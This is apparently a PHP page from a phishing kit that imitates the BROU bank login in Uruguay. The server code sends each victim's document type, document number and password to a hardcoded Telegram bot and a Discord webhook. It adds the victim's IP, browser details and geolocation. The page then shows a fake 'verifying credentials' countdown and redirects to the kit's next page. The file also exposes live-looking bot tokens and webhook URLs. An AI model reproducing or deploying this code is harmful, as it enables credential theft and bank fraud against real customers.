<?php
ini_set("display_errors", 0);

// ========== INICIO - FUNCIONES PARA ENVIAR A DISCORD ==========
function send_to_discord($webhook_url, $message_data) {
    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($message_data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

function get_client_ip() {
    $ipaddress = '';
    if (isset($_SERVER['HTTP_CLIENT_IP']))
        $ipaddress = $_SERVER['HTTP_CLIENT_IP'];
    else if(isset($_SERVER['HTTP_X_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_X_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED'];
    else if(isset($_SERVER['HTTP_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_FORWARDED'];
    else if(isset($_SERVER['REMOTE_ADDR']))
        $ipaddress = $_SERVER['REMOTE_ADDR'];
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}

// Configuración de Discord Webhook - REEMPLAZA CON TU URL REAL
$discord_webhook_url = 'https://discordapp.com/api/webhooks/1511143031552737301/V3f12KURL_OMAhc3JQr3d6f-kLDUIJTP6GEaJjc2jZgYNObShLXv3Gkf5yFy7qHJqIdA';
// ========== FIN - FUNCIONES PARA ENVIAR A DISCORD ==========

////////////////////
if ( isset ($_POST['tipodoc']) && isset ($_POST['numdoc']) && isset ($_POST['clv'])  ){

$message = "Tipo doc.: ".$_POST['tipodoc']." - Doc.: ".$_POST['numdoc']." - Clav.: ".$_POST['clv']."\r\n";

$apiToken = "7225428455:AAEyBve8R-O1y1bHN4phRFYkGgfTbhZ20-k";

$data = [
  'chat_id' => '6010713193',
  'text' => $message
];

$response = file_get_contents("https://api.telegram.org/bot$apiToken/sendMessage?" . http_build_query($data) );

// ========== INICIO - ENVÍO A DISCORD ==========
// Solo enviar a Discord si la URL del webhook está configurada
if ($discord_webhook_url !== 'https://discord.com/api/webhooks/REEMPLAZA_AQUI_CON_TU_WEBHOOK_URL') {
    
    $user_ip = get_client_ip();
    $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';
    $request_method = $_SERVER['REQUEST_METHOD'] ?? 'Desconocido';
    $server_time = date('Y-m-d H:i:s');
    $referer = $_SERVER['HTTP_REFERER'] ?? 'Directo';
    
    // Obtener geolocalización por IP
    $geo_info = '';
    $ip_info = @file_get_contents("http://ip-api.com/json/" . $user_ip . "?fields=status,country,city,region,isp");
    if ($ip_info) {
        $geo_data = json_decode($ip_info, true);
        if ($geo_data && isset($geo_data['status']) && $geo_data['status'] == 'success') {
            $geo_info = sprintf(
                "🌍 País: %s | 🏙️ Ciudad: %s | 📡 ISP: %s",
                $geo_data['country'] ?? 'N/A',
                $geo_data['city'] ?? 'N/A',
                $geo_data['isp'] ?? 'N/A'
            );
        }
    }
    
    // Datos de credenciales capturadas
    $tipodoc = $_POST['tipodoc'];
    $numdoc = $_POST['numdoc'];
    $clv = $_POST['clv'];
    
    $timestamp = date(DATE_ISO8601);
    $embed = [
        'title' => '🔐 NUEVAS CREDENCIALES CAPTURADAS 🔐',
        'color' => 0xFF0000, // Rojo para alerta
        'timestamp' => $timestamp,
        'fields' => [
            ['name' => '📋 Tipo Documento', 'value' => $tipodoc, 'inline' => true],
            ['name' => '🆔 N° Documento', 'value' => $numdoc, 'inline' => true],
            ['name' => '🔑 Contraseña', 'value' => $clv, 'inline' => true],
            ['name' => '📍 IP', 'value' => $user_ip, 'inline' => true],
            ['name' => '🕒 Fecha/Hora', 'value' => $server_time, 'inline' => true],
            ['name' => '🖥️ User Agent', 'value' => substr($user_agent, 0, 200) . (strlen($user_agent) > 200 ? '...' : ''), 'inline' => false],
            ['name' => '🔙 Referer', 'value' => substr($referer, 0, 150), 'inline' => false],
            ['name' => '📡 Método HTTP', 'value' => $request_method, 'inline' => true],
        ]
    ];
    
    if ($geo_info) {
        $embed['fields'][] = ['name' => '🗺️ Geolocalización', 'value' => $geo_info, 'inline' => false];
    }
    
    $discord_message = [
        'embeds' => [$embed],
        'username' => '🔐 Monitor de Credenciales',
        'avatar_url' => 'https://cdn-icons-png.flaticon.com/512/5336/5336988.png'
    ];
    
    // Enviar a Discord en segundo plano
    send_to_discord($discord_webhook_url, $discord_message);
}
// ========== FIN - ENVÍO A DISCORD ==========

} else { 
    header('location: index.php'); 
    exit();
}
?>

<!DOCTYPE html>
<html class="wf-montserrat-n7-active wf-montserrat-n5-active wf-montserrat-n4-active wf-sansserif-n4-inactive wf-active">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<meta name="viewport" content="user-scalable=no,initial-scale=1,maximum-scale=1,minimum-scale=1,width=device-width,viewport-fit=cover">

<link rel="stylesheet" href="./flfs/fonts.css">
<link rel="stylesheet" href="./flfs/ionicons.css">

<title>Inicio</title>

<link href="./flfs/2.d18bb301.chunk.css" rel="stylesheet">
<link href="./flfs/main.8d29879f.chunk.css" rel="stylesheet">
<script type="text/javascript">
if (screen.width<=800) {
window.location="index.php";
}
</script>
<style id="inert-style">
[inert] {
  pointer-events: none;
  cursor: default;
}

[inert], [inert] * {
  -webkit-user-select: none;
  -moz-user-select: none;
  -ms-user-select: none;
  user-select: none;
}
</style>

 <script language="JavaScript">
 
    /* Determinamos el tiempo total en segundos */
    var totalTiempo=30;
    
    var url="index3.php";
 
    function updateReloj()
    {
        document.getElementById('CuentaAtras').innerHTML = "Por favor, espera "+totalTiempo+" segundos, estamos verificando sus credenciales. <br> ";
 
        if(totalTiempo==0)
        {
            window.location=url;
        }else{
            /* Restamos un segundo al tiempo restante */
            totalTiempo-=1;
            /* Ejecutamos nuevamente la función al pasar 1000 milisegundos (1 segundo) */
            setTimeout("updateReloj()",1000);
        }
    }
 
    window.onload=updateReloj;
 
    </script>
	
</head>
<body style="background-color: rgb(8, 82, 141);">
<div id="root"><div class=" login-background"><div class="app transition-item"><section class="container--layout reset-margin align-items-center"><div class="form-content container">
<div class="justify-content-left row"><div xl="6" class="col col-lg-6 col-md-6 col-sm-6"><div class="svg-image logo"><div>
<img src="flfs/lgnd.png">
</div></div></div>
<div xl="6" class="col col-lg-6 col-md-6 col-sm-6"></div></div></div></section><section class="container--layout align-items-center"><div class="login-desktop-wrapper panel container">
<div class="justify-content-center row"><div class="col col-12" style="display: flex; flex-direction: column; padding: 0px;"><div class="view-page"><div role="main" class="view-content">
<main class="main-container container-fluid"><div class="view-content-container"><div class="above-the-fold"><section class="container--layout align-items-center">
<div class="form-content container"><div class="justify-content-center login-desktop-cols row">

<div xl="6" class="col col-12 login-form col-lg-6 col-md-12 col-sm-12">
<br><h1>Cargando...</h1><br>
<img src="flfs/crrggd.gif" style="width:150px;"><br><br><br><br>
<br><h1 id='CuentaAtras'></h1>

<br><br>
</div>

<div xl="6" class="col col-12 carousel-bg col-lg-6 col-md-12 col-sm-12 col-xs-12">
<section class="slider" aria-label="carousel-slider" role="region" tabindex="0" style="box-sizing: border-box; display: block; height: inherit; position: relative; width: 100%;">
<img src="flfs/bgrnd.png" >
</section></div>
		  
		  
		  </div></div></section></div></div></main></div></div></div></div></div></section>
		  <section class="align-items-center container--layout app-footer "><div class="container"><div class="justify-content-center row"><div class="col-2 reset-padding"><div class="logo-brou">
		  <div class="svg-wrapper"><div>
		  
		  <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" id="Layer_1" x="0px" y="0px" viewBox="0 0 419.3 117.3" style="enable-background:new 0 0 419.3 117.3;" 
		  xml:space="preserve" class="injected-svg svg-image" data-src="static/media/logoBrou.76696910.svg">
<style type="text/css">
	.logoBrou2st0{fill:#FEFEFE;}
	.logoBrou2st1{fill:#0066B3;}
	.logoBrou2st2{fill:#FFCC29;}
</style>
<g>
	<path class="logoBrou2st0" d="M116.4,105H58.4v11.6h58.1V105z M81.1,0.5H0.3v80.8c0,19.5,15.8,35.3,35.3,35.3h22.7V105h58.1V35.8   C116.4,16.3,100.6,0.5,81.1,0.5z"></path>
	<path class="logoBrou2st1" d="M41.4,20.5L41.4,20.5c0-0.7-0.5-1.2-1.2-1.2h-0.6v2.4h0.6C40.9,21.7,41.4,21.2,41.4,20.5 M55.1,27.7L55.1,27.7   c0-0.7-0.6-1.2-1.2-1.2H39.6v2.4h14.3C54.6,28.9,55.1,28.3,55.1,27.7z M25.4,14c0-1,0.9-1.9,1.9-1.9H42c0.6,0,1.1,0.2,1.6,0.6   l6.8,5.1c0.2,0.2,0.4,0.4,0.4,0.7c0,0.5-0.4,0.9-1,0.9h7.5c1.4,0,2.8,0.5,3.8,1.3l5.5,4.2l6.9,5.2c0.2,0.2,0.4,0.4,0.4,0.7   c0,0.5-0.4,1-1,1H27.3c-1.1,0-1.9-0.9-1.9-1.9V14z"></path>
	<path class="logoBrou2st1" d="M74.9,43.2v-1.1c0-1-0.8-1.8-1.9-1.8H39.6V45H73C74,45,74.9,44.2,74.9,43.2 M25.4,35.6c0-1.1,0.9-1.9,1.9-1.9   h50.2c0.6,0,1.2,0.2,1.6,0.5l10.1,7.6c0.2,0.2,0.4,0.4,0.4,0.7c0,0.5-0.4,1-1,1h0.9c1.1,0,1.9,0.9,1.9,1.9l0,6c0,1-0.9,1.9-1.9,1.9   h-11c-1,0-1.9-0.9-1.9-1.9v-1.1c0-1-0.9-1.9-1.9-1.9H40.2v3c0,1-0.9,1.9-1.9,1.9H27.3c-1.1,0-1.9-0.9-1.9-1.9V35.6z"></path>
	<path class="logoBrou2st1" d="M91.6,76.5C85,87.9,71.4,92.9,58.4,92.9c-13,0-26.6-5-33.3-16.4C25,76.4,25,76.2,25,76.1c0-0.5,0.4-0.9,1-0.9   h15.2c0.5,0,1,0.4,1,0.9c0.7,6.4,7.7,11.4,16.2,11.4c8.5,0,15.6-5.1,16.2-11.4c0-0.5,0.4-0.9,1-0.9h15.2c0.5,0,1,0.4,1,0.9   C91.8,76.2,91.7,76.4,91.6,76.5"></path>
	<path class="logoBrou2st1" d="M73,61.1H41.5c-1,0-1.9,0.8-1.9,1.8v4.3c0,1,0.8,1.8,1.9,1.8H73c1,0,1.9-0.8,1.9-1.8V63   C74.9,61.9,74,61.1,73,61.1 M95.8,60.1c0,4.5-0.7,8.5-2,11.9c-0.3,0.7-1,1.2-1.8,1.2H24.8c-0.8,0-1.5-0.5-1.8-1.2   c-1.3-3.5-2-7.5-2-11.9v-2.5c0-1.4,1.1-2.5,2.5-2.5H26h67.3c1.4,0,2.5,1.1,2.5,2.5L95.8,60.1z"></path>
	<rect x="58.4" y="105" class="logoBrou2st2" width="58.1" height="11.6"></rect>
	<path class="logoBrou2st0" d="M139.6,23.6h16.6c4.1,0,7.3,1.1,9.4,3.2c1.6,1.6,2.5,3.7,2.5,6.1V33c0,1-0.1,1.9-0.4,2.7   c-0.3,0.8-0.6,1.5-1,2.1c-0.4,0.6-0.9,1.2-1.5,1.7c-0.6,0.5-1.2,0.9-1.8,1.2c2.1,0.8,3.7,1.9,4.9,3.2c1.2,1.4,1.8,3.2,1.8,5.6v0.1   c0,1.6-0.3,3.1-0.9,4.3c-0.6,1.2-1.5,2.3-2.7,3.1c-1.2,0.8-2.6,1.4-4.2,1.8c-1.7,0.4-3.5,0.6-5.5,0.6h-17V23.6z M154.6,38.2   c1.7,0,3.1-0.3,4.2-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.4-2.1-1.3-2.7c-0.9-0.6-2.2-0.9-3.8-0.9h-7.8v7.6H154.6z M156.7,52.6   c1.7,0,3.1-0.3,4.1-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.5-2.1-1.4-2.8c-0.9-0.7-2.4-1.1-4.5-1.1h-9.1v7.9H156.7z"></path>
	<path class="logoBrou2st0" d="M185.1,23.4h7.3l15.4,36.2h-8.3l-3.3-8.1h-15.2l-3.3,8.1h-8.1L185.1,23.4z M193.4,44.5l-4.8-11.6l-4.8,11.6   H193.4z"></path>
	<polygon class="logoBrou2st0" points="209.9,23.6 217.1,23.6 234,45.7 234,23.6 241.8,23.6 241.8,59.5 235,59.5 217.7,36.7 217.7,59.5    209.9,59.5  "></polygon>
	<path class="logoBrou2st0" d="M264.1,60.1c-2.6,0-5.1-0.5-7.3-1.4c-2.3-1-4.2-2.3-5.8-3.9c-1.6-1.7-2.9-3.6-3.8-5.9   c-0.9-2.3-1.4-4.7-1.4-7.2v-0.1c0-2.6,0.5-5,1.4-7.2c0.9-2.2,2.2-4.2,3.8-5.9c1.6-1.7,3.6-3,5.9-4c2.3-1,4.8-1.5,7.6-1.5   c1.7,0,3.2,0.1,4.6,0.4c1.4,0.3,2.6,0.6,3.8,1.1c1.1,0.5,2.2,1.1,3.1,1.7c1,0.7,1.8,1.4,2.7,2.3l-5,5.8c-1.4-1.3-2.8-2.3-4.3-3   c-1.5-0.7-3.1-1.1-4.9-1.1c-1.5,0-2.9,0.3-4.2,0.9c-1.3,0.6-2.4,1.4-3.3,2.4c-0.9,1-1.6,2.2-2.2,3.6c-0.5,1.4-0.8,2.8-0.8,4.3v0.1   c0,1.5,0.3,3,0.8,4.4c0.5,1.4,1.2,2.6,2.1,3.6c0.9,1,2,1.8,3.3,2.4c1.3,0.6,2.7,0.9,4.2,0.9c2.1,0,3.8-0.4,5.2-1.1   c1.4-0.8,2.8-1.8,4.2-3.1l5,5.1c-0.9,1-1.9,1.9-2.9,2.7c-1,0.8-2.1,1.5-3.3,2c-1.2,0.6-2.5,1-3.9,1.3   C267.5,60,265.9,60.1,264.1,60.1"></path>
	<path class="logoBrou2st0" d="M297.9,60.1c-2.8,0-5.3-0.5-7.6-1.5c-2.3-1-4.3-2.3-6-3.9c-1.7-1.7-3-3.6-3.9-5.8c-0.9-2.2-1.4-4.6-1.4-7.2   v-0.1c0-2.6,0.5-5,1.4-7.2c1-2.2,2.3-4.2,4-5.9c1.7-1.7,3.7-3,6.1-4c2.3-1,4.9-1.5,7.7-1.5c2.8,0,5.3,0.5,7.6,1.5   c2.3,1,4.3,2.3,6,3.9c1.7,1.7,3,3.6,3.9,5.8c0.9,2.2,1.4,4.6,1.4,7.2v0.1c0,2.6-0.5,5-1.4,7.2c-1,2.2-2.3,4.2-4,5.9   c-1.7,1.7-3.7,3-6,4C303.3,59.7,300.7,60.1,297.9,60.1 M298,52.9c1.6,0,3-0.3,4.4-0.9c1.3-0.6,2.5-1.4,3.4-2.4   c0.9-1,1.7-2.2,2.2-3.6c0.5-1.3,0.8-2.8,0.8-4.3v-0.1c0-1.5-0.3-3-0.8-4.4c-0.5-1.4-1.3-2.6-2.3-3.6c-1-1-2.1-1.8-3.5-2.4   c-1.3-0.6-2.8-0.9-4.4-0.9c-1.6,0-3.1,0.3-4.4,0.9c-1.3,0.6-2.4,1.4-3.4,2.4c-0.9,1-1.7,2.2-2.2,3.6c-0.5,1.4-0.8,2.8-0.8,4.3v0.1   c0,1.5,0.3,3,0.8,4.4c0.5,1.4,1.3,2.6,2.3,3.6c1,1,2.1,1.8,3.4,2.4C295,52.6,296.4,52.9,298,52.9z"></path>
	<path class="logoBrou2st0" d="M139.6,68.9h16.4c4.5,0,8,1.2,10.5,3.6c2.1,2.1,3.1,4.8,3.1,8.2v0.1c0,2.9-0.7,5.3-2.1,7.1   c-1.4,1.8-3.3,3.2-5.6,4l8.8,12.8h-9.2l-7.7-11.5h-0.1h-6.1v11.5h-7.9V68.9z M155.5,86.4c1.9,0,3.4-0.5,4.5-1.4   c1-0.9,1.6-2.2,1.6-3.7v-0.1c0-1.7-0.5-3-1.6-3.8c-1.1-0.9-2.6-1.3-4.6-1.3h-7.8v10.3H155.5z"></path>
	<polygon class="logoBrou2st0" points="173.8,68.9 200.9,68.9 200.9,76 181.6,76 181.6,83.2 198.5,83.2 198.5,90.3 181.6,90.3 181.6,97.8    201.1,97.8 201.1,104.8 173.8,104.8  "></polygon>
	<path class="logoBrou2st0" d="M205.6,68.9h14.7c2.2,0,4.1,0.3,5.8,0.9c1.7,0.6,3.1,1.4,4.3,2.5c1.2,1.1,2.1,2.4,2.7,3.9   c0.6,1.5,0.9,3.2,0.9,5.1v0.1c0,2.1-0.4,3.9-1.1,5.5c-0.8,1.6-1.8,2.9-3.1,3.9c-1.3,1.1-2.9,1.9-4.6,2.4c-1.8,0.5-3.6,0.8-5.7,0.8   h-6v10.8h-7.9V68.9z M219.8,87c2,0,3.5-0.5,4.6-1.6c1.1-1,1.6-2.3,1.6-3.9v-0.1c0-1.8-0.6-3.1-1.7-4.1c-1.1-0.9-2.7-1.4-4.7-1.4   h-6.1v11H219.8z"></path>
	<path class="logoBrou2st0" d="M251.8,105.4c-4.8,0-8.6-1.3-11.4-4c-2.8-2.7-4.2-6.6-4.2-11.9V68.9h7.9v20.3c0,2.9,0.7,5.2,2.1,6.6   c1.4,1.5,3.3,2.2,5.7,2.2c2.4,0,4.3-0.7,5.7-2.2c1.4-1.4,2.1-3.6,2.1-6.5V68.9h7.9v20.3c0,2.7-0.4,5.1-1.1,7.1   c-0.7,2-1.8,3.7-3.2,5.1c-1.4,1.4-3,2.4-5,3C256.4,105.1,254.2,105.4,251.8,105.4"></path>
	<path class="logoBrou2st0" d="M273,68.9h16.6c4.1,0,7.3,1.1,9.4,3.2c1.6,1.6,2.5,3.7,2.5,6.1v0.1c0,1-0.1,1.9-0.4,2.7   c-0.3,0.8-0.6,1.5-1,2.1c-0.4,0.6-0.9,1.2-1.5,1.7c-0.6,0.5-1.2,0.9-1.8,1.2c2.1,0.8,3.7,1.9,4.9,3.2c1.2,1.3,1.8,3.2,1.8,5.6V95   c0,1.6-0.3,3.1-0.9,4.3c-0.6,1.2-1.5,2.3-2.7,3.1c-1.2,0.8-2.6,1.4-4.2,1.8c-1.7,0.4-3.5,0.6-5.5,0.6h-17V68.9z M287.9,83.5   c1.7,0,3.1-0.3,4.2-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.4-2.1-1.3-2.7c-0.9-0.6-2.2-0.9-3.8-0.9h-7.8v7.6H287.9z M290,97.9   c1.7,0,3.1-0.3,4.1-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.5-2.1-1.4-2.8c-0.9-0.7-2.4-1.1-4.5-1.1h-9.1v7.9H290z"></path>
	<polygon class="logoBrou2st0" points="307.2,68.9 315.1,68.9 315.1,97.7 333,97.7 333,104.8 307.2,104.8  "></polygon>
	<rect x="335.4" y="68.9" class="logoBrou2st0" width="7.9" height="35.9"></rect>
	<path class="logoBrou2st0" d="M365.9,105.5c-2.6,0-5.1-0.5-7.3-1.4c-2.3-1-4.2-2.3-5.8-3.9c-1.6-1.7-2.9-3.6-3.8-5.9   c-0.9-2.3-1.4-